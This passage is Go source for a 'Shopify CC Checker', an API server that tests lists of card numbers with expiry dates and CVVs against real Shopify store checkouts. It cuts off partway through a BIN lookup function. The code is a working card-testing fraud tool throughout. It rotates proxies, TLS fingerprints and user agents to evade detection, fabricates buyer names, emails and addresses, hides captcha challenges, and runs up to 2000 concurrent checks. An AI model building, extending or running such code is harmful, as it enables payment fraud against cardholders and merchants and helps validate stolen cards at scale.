package main

// Shopify CC Checker — HTTP API server + checkout/vault engine
// Endpoint:
//   GET http://0.0.0.0:8081/?5455122802569146|12|26|543&proxy=host:port:user:pass
//   POST http://0.0.0.0:8081/batch   {"cards":["..."],"site":"example.com","proxy":""}
//   GET http://0.0.0.0:8081/health

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	fhttp "github.com/bogdanfinn/fhttp"
	tlsclient "github.com/bogdanfinn/tls-client"
	"github.com/bogdanfinn/tls-client/profiles"
)

// Persisted GraphQL operation IDs (extracted from Shopify checkout-web JS bundles).
const (
	opIDProposal            = "cd1c759d6c8ca754f501a6b4e91684ad8ba1553095acc86b54bb3aa840587dae"
	opIDSubmitForCompletion = "51ea6a6dd873dd6e77892cb78b9f9574626169f1f664e3914f21b280f80ac4d9"
	opIDPollForReceipt      = "658bb809ab07c0463243990c0c79fd8f2eacb112e7ea5c8f2cef6bc7b109127a"
)

type Address struct {
	Address1    string
	City        string
	PostalCode  string
	ZoneCode    string
	CountryCode string
	Phone       string
}

var addressBook = map[string][]Address{
	"US": {
		{"350 Fifth Ave", "New York", "10118", "NY", "US", "2125550100"},
		{"233 S Wacker Dr", "Chicago", "60606", "IL", "US", "3125550147"},
		{"1 Apple Park Way", "Cupertino", "95014", "CA", "US", "4085550100"},
		{"888 Brickell Ave", "Miami", "33131", "FL", "US", "3055550189"},
		{"100 Main St", "Houston", "77002", "TX", "US", "7135550142"},
		{"3180 W Sahara Ave", "Las Vegas", "89102", "NV", "US", "7025550198"},
		{"700 N Brand Blvd", "Glendale", "91203", "CA", "US", "8185550173"},
		{"1600 Pennsylvania Ave", "Washington", "20500", "DC", "US", "2025550100"},
	},
	"CA": {
		{"88 Queen St W", "Toronto", "M5H 2M4", "ON", "CA", "4165550198"},
		{"1055 W Georgia St", "Vancouver", "V6E 3P3", "BC", "CA", "6045550100"},
		{"1000 De La Commune", "Montreal", "H2L 1X3", "QC", "CA", "5145550145"},
		{"10123 99 St NW", "Edmonton", "T5J 3H1", "AB", "CA", "7805550110"},
	},
	"GB": {
		{"221B Baker St", "London", "NW1 6XE", "ENG", "GB", "2079460123"},
		{"1 Piccadilly", "London", "W1J 0DA", "ENG", "GB", "2074990234"},
		{"30 St Mary Axe", "London", "EC3A 8BF", "ENG", "GB", "2070717234"},
		{"12 George St", "Edinburgh", "EH2 2PF", "SCT", "GB", "1315550102"},
		{"5 Park Place", "Cardiff", "CF10 3DP", "WLS", "GB", "2920550191"},
	},
	"AU": {
		{"1 Martin Place", "Sydney", "2000", "NSW", "AU", "291234567"},
		{"120 Collins St", "Melbourne", "3000", "VIC", "AU", "396541234"},
		{"45 Eagle St", "Brisbane", "4000", "QLD", "AU", "732210000"},
		{"250 St Georges Tce", "Perth", "6000", "WA", "AU", "893211234"},
	},
	"IN": {
		{"221B MG Road", "Mumbai", "400001", "MH", "IN", "2222625757"},
		{"15 Brigade Road", "Bangalore", "560001", "KA", "IN", "8022221000"},
		{"10 Connaught Place", "New Delhi", "110001", "DL", "IN", "1123341234"},
		{"32 Anna Salai", "Chennai", "600002", "TN", "IN", "4428415678"},
		{"1 Park St", "Kolkata", "700016", "WB", "IN", "3322001234"},
	},
	"AE": {
		{"Burj Khalifa Tower", "Dubai", "00000", "DU", "AE", "97143231234"},
		{"Al Maryah Island", "Abu Dhabi", "00000", "AZ", "AE", "97126969696"},
		{"Hamdan St 55", "Dubai", "00000", "DU", "AE", "97143551234"},
	},
	"HK": {
		{"88 Queensway", "Admiralty", "999077", "HK", "HK", "85228689111"},
		{"Nathan Road 100", "Kowloon", "999077", "KL", "HK", "85227216688"},
	},
	"CN": {
		{"8 Zhongguancun St", "Beijing", "100080", "11", "CN", "1062512345"},
		{"100 Century Ave", "Shanghai", "200120", "31", "CN", "2150504000"},
	},
	"CH": {
		{"Gotthardstrasse 17", "Zurich", "8002", "ZH", "CH", "442012000"},
		{"Rue du Rhone 48", "Geneva", "1204", "GE", "CH", "227083300"},
	},
	"DE": {
		{"Unter den Linden 77", "Berlin", "10117", "BE", "DE", "3020450"},
		{"Maximilianstr 5", "Munich", "80539", "BY", "DE", "8921230"},
		{"Kaiserstr 10", "Frankfurt", "60311", "HE", "DE", "6921230"},
	},
	"FR": {
		{"1 Ave des Champs-Elysees", "Paris", "75008", "IDF", "FR", "140695000"},
		{"20 Rue de la Paix", "Paris", "75002", "IDF", "FR", "142333333"},
		{"3 Quai Sarrail", "Lyon", "69006", "ARA", "FR", "472406040"},
	},
	"NL": {
		{"Dam 1", "Amsterdam", "1012 JS", "NH", "NL", "2055000200"},
		{"Binnenhof 1A", "The Hague", "2513 AA", "ZH", "NL", "703564434"},
	},
	"SG": {
		{"1 Raffles Place", "Singapore", "048616", "SG", "SG", "65350001"},
		{"8 Marina View", "Singapore", "018960", "SG", "SG", "65350002"},
	},
	"JP": {
		{"2-1 Marunouchi", "Tokyo", "100-0005", "13", "JP", "332138888"},
		{"1-chome Namba", "Osaka", "542-0076", "27", "JP", "662414101"},
	},
	"MX": {
		{"Paseo de la Reforma 505", "Mexico City", "06600", "CMX", "MX", "5555550100"},
		{"Av Constitucion 1065", "Monterrey", "64000", "NLE", "MX", "8183330100"},
	},
	"SE": {{"Drottninggatan 53", "Stockholm", "111 21", "AB", "SE", "86790000"}},
	"NO": {{"Karl Johans Gate 22", "Oslo", "0026", "03", "NO", "22341000"}},
	"DK": {{"Stroget 5", "Copenhagen", "1001", "84", "DK", "33150000"}},
	"NZ": {
		{"1 Queen St", "Auckland", "1010", "AUK", "NZ", "93090000"},
		{"148 Lambton Quay", "Wellington", "6011", "WGN", "NZ", "44990000"},
		{"75 Cashel St", "Christchurch", "8011", "CAN", "NZ", "33660000"},
		{"50 Princes St", "Dunedin", "9016", "OTA", "NZ", "34774000"},
	},
}

var defaultAddresses = []Address{
	{"350 Fifth Ave", "New York", "10118", "NY", "US", "2125550100"},
	{"233 S Wacker Dr", "Chicago", "60606", "IL", "US", "3125550147"},
	{"1 Apple Park Way", "Cupertino", "95014", "CA", "US", "4085550100"},
	{"888 Brickell Ave", "Miami", "33131", "FL", "US", "3055550189"},
}

var currencyToCountry = map[string]string{
	"USD": "US", "GBP": "GB", "CAD": "CA",
	"CHF": "CH", "AUD": "AU", "EUR": "DE",
	"JPY": "JP", "SGD": "SG", "CNY": "CN",
	"NZD": "NZ", "MXN": "MX", "SEK": "SE",
	"NOK": "NO", "DKK": "DK",
	"INR": "IN", "HKD": "HK", "AED": "AE",
}

var deliveryFallbackCC = map[string]string{
	"NZ": "AU", "AU": "US", "GB": "US", "DE": "US",
	"FR": "US", "JP": "US", "IN": "US", "SG": "US",
	"HK": "US", "CN": "US", "AE": "US", "CA": "US",
	"SE": "US", "NO": "US", "DK": "US", "MX": "US",
	"CH": "US",
}

type UAProfile struct {
	UA         string
	ChUA       string
	ChMobile   string
	ChPlatform string
}

var uaProfiles = []UAProfile{
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36", `"Chromium";v="146", "Google Chrome";v="146", "Not-A.Brand";v="24"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0", `"Chromium";v="146", "Not-A.Brand";v="24", "Microsoft Edge";v="146"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15", "", "", ""},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.15", "", "", ""},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6.1 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/124.0.6367.88 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36", `"Chromium";v="146", "Google Chrome";v="146", "Not-A.Brand";v="24"`, "?0", `"Windows"`},
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0", `"Chromium";v="146", "Not-A.Brand";v="24", "Microsoft Edge";v="146"`, "?0", `"Windows"`},
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, "?0", `"Windows"`},
}

var (
	firstNames = []string{
		"James", "John", "Robert", "Michael", "William", "David", "Richard",
		"Joseph", "Thomas", "Charles", "Christopher", "Daniel", "Matthew",
		"Anthony", "Mark", "Donald", "Steven", "Paul", "Andrew", "Kenneth",
		"Joshua", "Kevin", "Brian", "George", "Timothy", "Ronald", "Edward",
		"Jason", "Jeffrey", "Ryan", "Jacob", "Gary", "Nicholas", "Eric",
		"Jonathan", "Stephen", "Larry", "Justin", "Scott", "Brandon",
		"Mary", "Patricia", "Jennifer", "Linda", "Barbara", "Susan", "Jessica",
		"Sarah", "Karen", "Lisa", "Nancy", "Betty", "Margaret", "Sandra",
		"Ashley", "Dorothy", "Kimberly", "Emily", "Donna", "Michelle", "Carol",
		"Amanda", "Melissa", "Deborah", "Stephanie", "Rebecca", "Sharon",
		"Laura", "Cynthia", "Kathleen", "Amy", "Angela", "Shirley", "Anna",
		"Brenda", "Pamela", "Emma", "Nicole", "Helen", "Samantha", "Katherine",
		"Christine", "Debra", "Rachel", "Carolyn", "Janet", "Catherine", "Maria",
	}
	lastNames = []string{
		"Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
		"Davis", "Rodriguez", "Martinez", "Hernandez", "Lopez", "Gonzalez",
		"Wilson", "Anderson", "Thomas", "Taylor", "Moore", "Jackson", "Martin",
		"Lee", "Perez", "Thompson", "White", "Harris", "Sanchez", "Clark",
		"Ramirez", "Lewis", "Robinson", "Walker", "Young", "Allen", "King",
		"Wright", "Scott", "Torres", "Nguyen", "Hill", "Flores", "Green",
		"Adams", "Nelson", "Baker", "Hall", "Rivera", "Campbell", "Mitchell",
		"Carter", "Roberts", "Turner", "Phillips", "Evans", "Collins", "Stewart",
		"Morris", "Murphy", "Cook", "Rogers", "Gutierrez", "Ortiz", "Morgan",
		"Cooper", "Peterson", "Bailey", "Reed", "Kelly", "Howard", "Ramos",
		"Kim", "Cox", "Ward", "Richardson", "Watson", "Brooks", "Chavez",
		"Wood", "James", "Bennett", "Gray", "Mendoza", "Ruiz", "Hughes",
		"Price", "Butler", "Foster", "Bryant", "Alexander", "Russell", "Griffin",
		"Diaz", "Hayes", "Myers", "Ford", "Hamilton", "Graham", "Sullivan",
	}
	emailDomains = []string{
		"gmail.com", "yahoo.com", "outlook.com", "hotmail.com",
		"icloud.com", "me.com", "mac.com",
		"protonmail.com", "pm.me",
		"aol.com", "live.com", "msn.com",
	}
	acceptLangs = []string{
		"en-US,en;q=0.9",
		"en-GB,en;q=0.9,en-US;q=0.8",
		"en-US,en;q=0.8,en-GB;q=0.6",
	}
)

var apiStartTime = time.Now()

var (
	sites        []string
	sitesAtom    atomic.Value
	sitesMu      sync.RWMutex
	binCache     sync.Map
	pciSemaphore = make(chan struct{}, 500)
	tlsProfiles  = []profiles.ClientProfile{
		profiles.Chrome_120,
		profiles.Chrome_124,
		profiles.Chrome_131,
		profiles.Firefox_120,
		profiles.Safari_IOS_17_0,
	}
)

var workerSem = make(chan struct{}, maxWorkers)
var activeWorkers atomic.Int64

const (
	maxWorkers         = 2000
	batchWorkers       = 1000
	maxRetries         = 3
	httpTimeoutSec     = 15
	vaultTimeoutSec    = 18
	maxIdleConnsPerHost = 200
	maxConnsPerHost    = 0
)

func loadSites() []string {
	path := os.Getenv("SITES_FILE")
	if path == "" {
		path = "sites.txt"
	}
	f, err := os.Open(path)
	if err != nil {
		return nil
	}
	defer f.Close()

	var list []string
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		list = append(list, line)
	}
	return list
}

func setSites(list []string) {
	sitesMu.Lock()
	sites = append([]string(nil), list...)
	sitesMu.Unlock()
	sitesAtom.Store(append([]string(nil), list...))
}

func getSites() []string {
	if v := sitesAtom.Load(); v != nil {
		if s, ok := v.([]string); ok && len(s) > 0 {
			return s
		}
	}
	sitesMu.RLock()
	defer sitesMu.RUnlock()
	return append([]string(nil), sites...)
}

func pickSite(override string) (string, error) {
	if s := strings.TrimSpace(override); s != "" {
		return s, nil
	}
	list := getSites()
	if len(list) == 0 {
		return "", fmt.Errorf("no site provided and no sites loaded (set ?site= or SITES_FILE)")
	}
	return list[rand.Intn(len(list))], nil
}

// Utility helpers
func pickUAProfile() UAProfile { return uaProfiles[rand.Intn(len(uaProfiles))] }

func pickAddr(rawURL string) Address {
	u, err := url.Parse(rawURL)
	tld := ""
	if err == nil {
		parts := strings.Split(u.Hostname(), ".")
		if len(parts) > 0 {
			tld = strings.ToUpper(parts[len(parts)-1])
		}
	}
	if addrs, ok := addressBook[tld]; ok {
		return addrs[rand.Intn(len(addrs))]
	}
	return defaultAddresses[rand.Intn(len(defaultAddresses))]
}

func pickAddrByCountry(cc string) Address {
	if addrs, ok := addressBook[strings.ToUpper(cc)]; ok {
		return addrs[rand.Intn(len(addrs))]
	}
	return defaultAddresses[rand.Intn(len(defaultAddresses))]
}

func randomName() (string, string) {
	return firstNames[rand.Intn(len(firstNames))], lastNames[rand.Intn(len(lastNames))]
}

func generateEmail(first, last string) string {
	n := rand.Intn(999) + 1
	variants := []string{
		strings.ToLower(first) + "." + strings.ToLower(last),
		strings.ToLower(first) + strings.ToLower(last),
		strings.ToLower(first) + strings.ToLower(last) + strconv.Itoa(n),
		strings.ToLower(string(first[0])) + strings.ToLower(last),
		strings.ToLower(string(first[0])) + strings.ToLower(last) + strconv.Itoa(n),
		strings.ToLower(first) + "_" + strings.ToLower(last),
		strings.ToLower(last) + "." + strings.ToLower(first),
	}
	return variants[rand.Intn(len(variants))] + "@" + emailDomains[rand.Intn(len(emailDomains))]
}

func buildProxyURL(proxyStr string) string {
	if proxyStr == "" {
		return ""
	}
	s := strings.TrimSpace(proxyStr)
	if strings.HasPrefix(s, "http://") || strings.HasPrefix(s, "https://") || strings.HasPrefix(s, "socks") {
		return s
	}
	parts := strings.Split(s, ":")
	switch len(parts) {
	case 2:
		return "http://" + s
	case 4:
		return fmt.Sprintf("http://%s:%s@%s:%s", parts[2], parts[3], parts[0], parts[1])
	case 3:
		return "http://" + s
	}
	return "http://" + s
}

func extractBetween(text, start, end string) string {
	idx := strings.Index(text, start)
	if idx == -1 {
		return ""
	}
	rest := text[idx+len(start):]
	idx2 := strings.Index(rest, end)
	if idx2 == -1 {
		return ""
	}
	return rest[:idx2]
}

func isCaptchaRequired(text string) bool {
	up := strings.ToUpper(text)
	for _, kw := range []string{"CAPTCHA_REQUIRED", `"CODE":"CAPTCHA_REQUIRED"`, "CAPTCHA CHALLENGE", "HCAPTCHA", "H-CAPTCHA"} {
		if strings.Contains(up, kw) {
			return true
		}
	}
	return false
}

func sanitizeMsg(msg string) string {
	if isCaptchaRequired(msg) {
		return "CARD_DECLINED"
	}
	if genericCodes[strings.ToUpper(strings.TrimSpace(msg))] {
		return "CARD_DECLINED"
	}
	return msg
}

var _codeRe = regexp.MustCompile(`(?i)(PAYMENTS_[A-Z_]+|CARD_[A-Z_]+|[A-Z]+_[A-Z]+_[A-Z_]+|[A-Z]+_[A-Z_]+)`)
var _codeRe2 = regexp.MustCompile(`(?i)code["']?\s*[:=]\s*["']?([^"',]+)["']?`)

var genericCodes = map[string]bool{
	"UNKNOWN": true, "UNKNOWN_ERROR": true, "GENERIC_ERROR": true,
	"PAYMENT_FAILED": true, "ERROR": true, "FAILED": true,
}

func extractCleanResponse(msg string) string {
	if msg == "" {
		return "UNKNOWN_ERROR"
	}
	up := strings.ToUpper(strings.TrimSpace(msg))
	if genericCodes[up] {
		return "CARD_DECLINED"
	}
	if m := _codeRe.FindString(msg); m != "" && strings.Contains(m, "_") && len(m) < 50 {
		cleaned := strings.Trim(m, `{}:'" `)
		if genericCodes[strings.ToUpper(cleaned)] {
			return "CARD_DECLINED"
		}
		return cleaned
	}
	if ms := _codeRe2.FindStringSubmatch(msg); len(ms) > 1 {
		v := strings.TrimSpace(ms[1])
		if strings.Contains(v, "_") && len(v) < 50 {
			if genericCodes[strings.ToUpper(v)] {
				return "CARD_DECLINED"
			}
			return v
		}
	}
	if len(msg) > 50 {
		return msg[:50]
	}
	return msg
}

func parseHostname(rawURL string) string {
	u, err := url.Parse(rawURL)
	if err != nil {
		return rawURL
	}
	return u.Hostname()
}

func parseCardString(raw string) (cc, mes, ano, cvv string, ok bool) {
	parts := strings.Split(strings.TrimSpace(raw), "|")
	if len(parts) < 4 {
		return "", "", "", "", false
	}
	cc = strings.TrimSpace(parts[0])
	mes = strings.TrimSpace(parts[1])
	ano = strings.TrimSpace(parts[2])
	cvv = strings.TrimSpace(parts[3])
	if len(cc) < 12 || cvv == "" {
		return "", "", "", "", false
	}
	if len(mes) == 1 {
		mes = "0" + mes
	}
	if len(ano) == 4 {
		ano = ano[2:]
	}
	return cc, mes, ano, cvv, true
}

// TLS client builder
func newTLSClient(proxyURL string) (tlsclient.HttpClient, error) {
	profile := tlsProfiles[rand.Intn(len(tlsProfiles))]
	idleTimeout := 60 * time.Second
	opts := []tlsclient.HttpClientOption{
		tlsclient.WithTimeoutSeconds(httpTimeoutSec),
		tlsclient.WithClientProfile(profile),
		tlsclient.WithRandomTLSExtensionOrder(),
		tlsclient.WithInsecureSkipVerify(),
		tlsclient.WithCookieJar(tlsclient.NewCookieJar()),
		tlsclient.WithTransportOptions(&tlsclient.TransportOptions{
			MaxIdleConns:        maxIdleConnsPerHost * 2,
			MaxIdleConnsPerHost: maxIdleConnsPerHost,
			MaxConnsPerHost:     maxConnsPerHost,
			IdleConnTimeout:     &idleTimeout,
		}),
	}
	if proxyURL != "" {
		opts = append(opts, tlsclient.WithProxyUrl(proxyURL))
	}
	return tlsclient.NewHttpClient(tlsclient.NewNoopLogger(), opts...)
}

func doGQLRequest(client tlsclient.HttpClient, gqlURL string, params map[string]string, headers map[string]string, body map[string]interface{}) (int, string, error) {
	bodyBytes, _ := json.Marshal(body)

	buildReq := func() (*fhttp.Request, error) {
		req, err := fhttp.NewRequest("POST", gqlURL, bytes.NewReader(bodyBytes))
		if err != nil {
			return nil, err
		}
		req.Header = fhttp.Header{
			"content-type": []string{"application/json"},
			"accept":       []string{"application/json, text/plain, */*"},
			fhttp.HeaderOrderKey: []string{
				"content-type", "accept", "accept-language",
				"origin", "referer", "user-agent",
				"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
				"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site",
				"shopify-checkout-client", "shopify-checkout-source",
				"x-checkout-one-session-token",
				"x-checkout-web-build-id", "x-checkout-web-deploy-stage",
				"x-checkout-web-server-handling", "x-checkout-web-server-rendering",
				"x-checkout-web-source-id",
			},
		}
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		if len(params) > 0 {
			q := req.URL.Query()
			for k, v := range params {
				q.Set(k, v)
			}
			req.URL.RawQuery = q.Encode()
		}
		return req, nil
	}

	doOnce := func() (int, string, error) {
		req, err := buildReq()
		if err != nil {
			return 0, "", err
		}
		resp, err := client.Do(req)
		if err != nil {
			return 0, "", err
		}
		defer resp.Body.Close()
		rb, _ := io.ReadAll(resp.Body)
		return resp.StatusCode, string(rb), nil
	}

	sc, txt, err := doOnce()
	if err == nil && (sc == 429 || sc == 503) {
		time.Sleep(time.Duration(800+rand.Intn(800)) * time.Millisecond)
		sc, txt, err = doOnce()
	}
	return sc, txt, err
}

// Product fetching
type ProductResult struct {
	Site             string
	Price            string
	VariantID        string
	RequiresShipping bool
}

var skipProductTypes = map[string]bool{
	"gift card": true, "gift cards": true, "gift_card": true, "gift_cards": true,
	"e-gift card": true, "egift card": true, "donation": true, "e-gift": true, "egift": true,
}
var skipHandleKeywords = []string{"gift-card", "giftcard", "gift_card", "e-gift", "egift", "donation"}

func fetchProducts(domain, proxyStr string) (*ProductResult, error) {
	if !strings.HasPrefix(domain, "http") {
		domain = "https://" + domain
	}
	proxyURL := buildProxyURL(proxyStr)

	tryFetch := func(px string) ([]map[string]interface{}, error) {
		client, err := newTLSClient(px)
		if err != nil {
			return nil, err
		}
		uap := uaProfiles[rand.Intn(len(uaProfiles))]
		req, _ := fhttp.NewRequest("GET", domain+"/products.json?limit=250", nil)
		req.Header = fhttp.Header{
			"user-agent":      []string{uap.UA},
			"accept":          []string{"application/json, text/javascript, */*; q=0.01"},
			"accept-language": []string{"en-US,en;q=0.9"},
			"referer":         []string{domain + "/"},
			"sec-fetch-dest":  []string{"empty"},
			"sec-fetch-mode":  []string{"cors"},
			"sec-fetch-site":  []string{"same-origin"},
			fhttp.HeaderOrderKey: []string{
				"user-agent", "accept", "accept-language", "referer",
				"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
				"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site",
			},
		}
		if uap.ChUA != "" {
			req.Header.Set("sec-ch-ua", uap.ChUA)
			req.Header.Set("sec-ch-ua-mobile", uap.ChMobile)
			req.Header.Set("sec-ch-ua-platform", uap.ChPlatform)
		}
		ctx, cancel := context.WithTimeout(context.Background(), 17*time.Second)
		defer cancel()
		req = req.WithContext(ctx)
		resp, err := client.Do(req)
		if err != nil {
			return nil, err
		}
		defer resp.Body.Close()
		if resp.StatusCode == 429 || resp.StatusCode == 503 {
			io.Copy(io.Discard, resp.Body)
			time.Sleep(time.Duration(600+rand.Intn(800)) * time.Millisecond)
			req2, _ := fhttp.NewRequest("GET", domain+"/products.json?limit=250", nil)
			req2.Header = req.Header
			ctx2, cancel2 := context.WithTimeout(context.Background(), 17*time.Second)
			defer cancel2()
			req2 = req2.WithContext(ctx2)
			resp2, err2 := client.Do(req2)
			if err2 != nil {
				return nil, err2
			}
			resp = resp2
		}
		if resp.StatusCode != 200 {
			return nil, fmt.Errorf("HTTP %d", resp.StatusCode)
		}
		var data map[string]interface{}
		if err := json.NewDecoder(resp.Body).Decode(&data); err != nil {
			return nil, err
		}
		prods, _ := data["products"].([]interface{})
		var out []map[string]interface{}
		for _, p := range prods {
			if pm, ok := p.(map[string]interface{}); ok {
				out = append(out, pm)
			}
		}
		return out, nil
	}

	var products []map[string]interface{}
	var fetchErr error
	if proxyURL != "" {
		products, fetchErr = tryFetch(proxyURL)
	}
	if fetchErr != nil || products == nil {
		products, fetchErr = tryFetch("")
	}
	if fetchErr != nil {
		return nil, fmt.Errorf("site error: %s", fetchErr.Error())
	}
	if len(products) == 0 {
		return nil, fmt.Errorf("no products found")
	}

	scan := func(skipUnavail bool) *ProductResult {
		bestPrice := float64(-1)
		var best *ProductResult
		for _, prod := range products {
			ptype := strings.ToLower(fmt.Sprintf("%v", prod["product_type"]))
			handle := strings.ToLower(fmt.Sprintf("%v", prod["handle"]))
			if skipProductTypes[ptype] {
				continue
			}
			skip := false
			for _, kw := range skipHandleKeywords {
				if strings.Contains(handle, kw) {
					skip = true
					break
				}
			}
			if skip {
				continue
			}
			variants, _ := prod["variants"].([]interface{})
			for _, v := range variants {
				vm, ok := v.(map[string]interface{})
				if !ok {
					continue
				}
				if avail, ok := vm["available"].(bool); ok && !avail && skipUnavail {
					continue
				}
				if rsp, ok := vm["requires_selling_plan"].(bool); ok && rsp {
					continue
				}
				priceStr := strings.ReplaceAll(fmt.Sprintf("%v", vm["price"]), ",", "")
				price, err := strconv.ParseFloat(priceStr, 64)
				if err != nil || price <= 0 {
					continue
				}
				ships := true
				if rs, ok := vm["requires_shipping"].(bool); ok {
					ships = rs
				}
				if bestPrice < 0 || price < bestPrice {
					bestPrice = price
					vidStr := ""
					switch vid := vm["id"].(type) {
					case float64:
						vidStr = strconv.FormatInt(int64(vid), 10)
					case json.Number:
						vidStr = vid.String()
					default:
						vidStr = fmt.Sprintf("%v", vid)
					}
					best = &ProductResult{
						Site:             domain,
						Price:            fmt.Sprintf("%.2f", price),
						VariantID:        vidStr,
						RequiresShipping: ships,
					}
				}
			}
		}
		return best
	}

	if r := scan(true); r != nil {
		return r, nil
	}
	if r := scan(false); r != nil {
		return r, nil
	}
	return nil, fmt.Errorf("no valid products with price > 0")
}

func fetchProductsPhysical(domain, proxyStr string) (*ProductResult, error) {
	res, err := fetchProducts(domain, proxyStr)
	if err != nil {
		return nil, err
	}
	if res != nil && res.RequiresShipping {
		return res, nil
	}
	proxyURL := buildProxyURL(proxyStr)
	tryFetch2 := func(px string) ([]map[string]interface{}, error) {
		client2, e2 := newTLSClient(px)
		if e2 != nil {
			return nil, e2
		}
		uap2 := uaProfiles[rand.Intn(len(uaProfiles))]
		req2, _ := fhttp.NewRequest("GET", domain+"/products.json?limit=250", nil)
		req2.Header = fhttp.Header{
			"user-agent":      []string{uap2.UA},
			"accept":          []string{"application/json"},
			"accept-language": []string{"en-US,en;q=0.9"},
			fhttp.HeaderOrderKey: []string{"user-agent", "accept", "accept-language"},
		}
		resp2, e2 := client2.Do(req2)
		if e2 != nil {
			return nil, e2
		}
		defer resp2.Body.Close()
		var d2 map[string]interface{}
		json.NewDecoder(resp2.Body).Decode(&d2)
		prods2, _ := d2["products"].([]interface{})
		var out2 []map[string]interface{}
		for _, p2 := range prods2 {
			if pm2, ok2 := p2.(map[string]interface{}); ok2 {
				out2 = append(out2, pm2)
			}
		}
		return out2, nil
	}
	var prods2 []map[string]interface{}
	if proxyURL != "" {
		prods2, _ = tryFetch2(proxyURL)
	}
	if len(prods2) == 0 {
		prods2, _ = tryFetch2("")
	}
	bestPrice := float64(-1)
	var bestProd *ProductResult
	for _, p := range prods2 {
		ptype := strings.ToLower(fmt.Sprintf("%v", p["product_type"]))
		if skipProductTypes[ptype] {
			continue
		}
		for _, v := range p["variants"].([]interface{}) {
			vm, ok := v.(map[string]interface{})
			if !ok {
				continue
			}
			ships := false
			if rs, ok2 := vm["requires_shipping"].(bool); ok2 {
				ships = rs
			}
			if !ships {
				continue
			}
			if avail, ok2 := vm["available"].(bool); ok2 && !avail {
				continue
			}
			priceStr := strings.ReplaceAll(fmt.Sprintf("%v", vm["price"]), ",", "")
			price, err2 := strconv.ParseFloat(priceStr, 64)
			if err2 != nil || price <= 0 {
				continue
			}
			if bestPrice < 0 || price < bestPrice {
				bestPrice = price
				vidStr := ""
				switch vid := vm["id"].(type) {
				case float64:
					vidStr = strconv.FormatInt(int64(vid), 10)
				case json.Number:
					vidStr = vid.String()
				default:
					vidStr = fmt.Sprintf("%v", vid)
				}
				bestProd = &ProductResult{
					Site:             domain,
					Price:            fmt.Sprintf("%.2f", price),
					VariantID:        vidStr,
					RequiresShipping: true,
				}
			}
		}
	}
	if bestProd != nil {
		return bestProd, nil
	}
	return nil, fmt.Errorf("no physical products found")
}

// BIN lookup
type BINInfo struct {
	Brand   string
	Type    string
	Level   string
	Bank    string
	Country string
	Flag    string
}

var binFallback = BINInfo{"-", "-", "-", "-", "-", "🌍"}

func binLookup(bin string) BINInfo {
	bin = strings.TrimSpace(bin)
	if len(bin) > 6 {
		bin = bin[:6]
	}
	if len(bin) < 6 {
		return binFallback
	}
	if v, ok := binCache.Load(bin); ok {
		return v.(BINInfo)
	}

	type attempt struct {
		url   string
		parse func([]byte) (BINInfo, bool)
	}
	attempts := []attempt{
		{
			"https://bins.antipublic.cc/bins/" + bin,
			func(b []byte) (BINInfo, bool) {
				var d map[string]interface{}
				if json.Unmarshal(b, &d) != nil {
					return binFallback, false
				}
				brand := fmt.Sprintf("%v", d["brand"])
				if brand == "" || brand == "<nil>" {
					return binFallback, false
				}
				return BINInfo{
					Brand: orDash(brand), Type: orDash(fmt.Sprintf("%v", d["type"])),
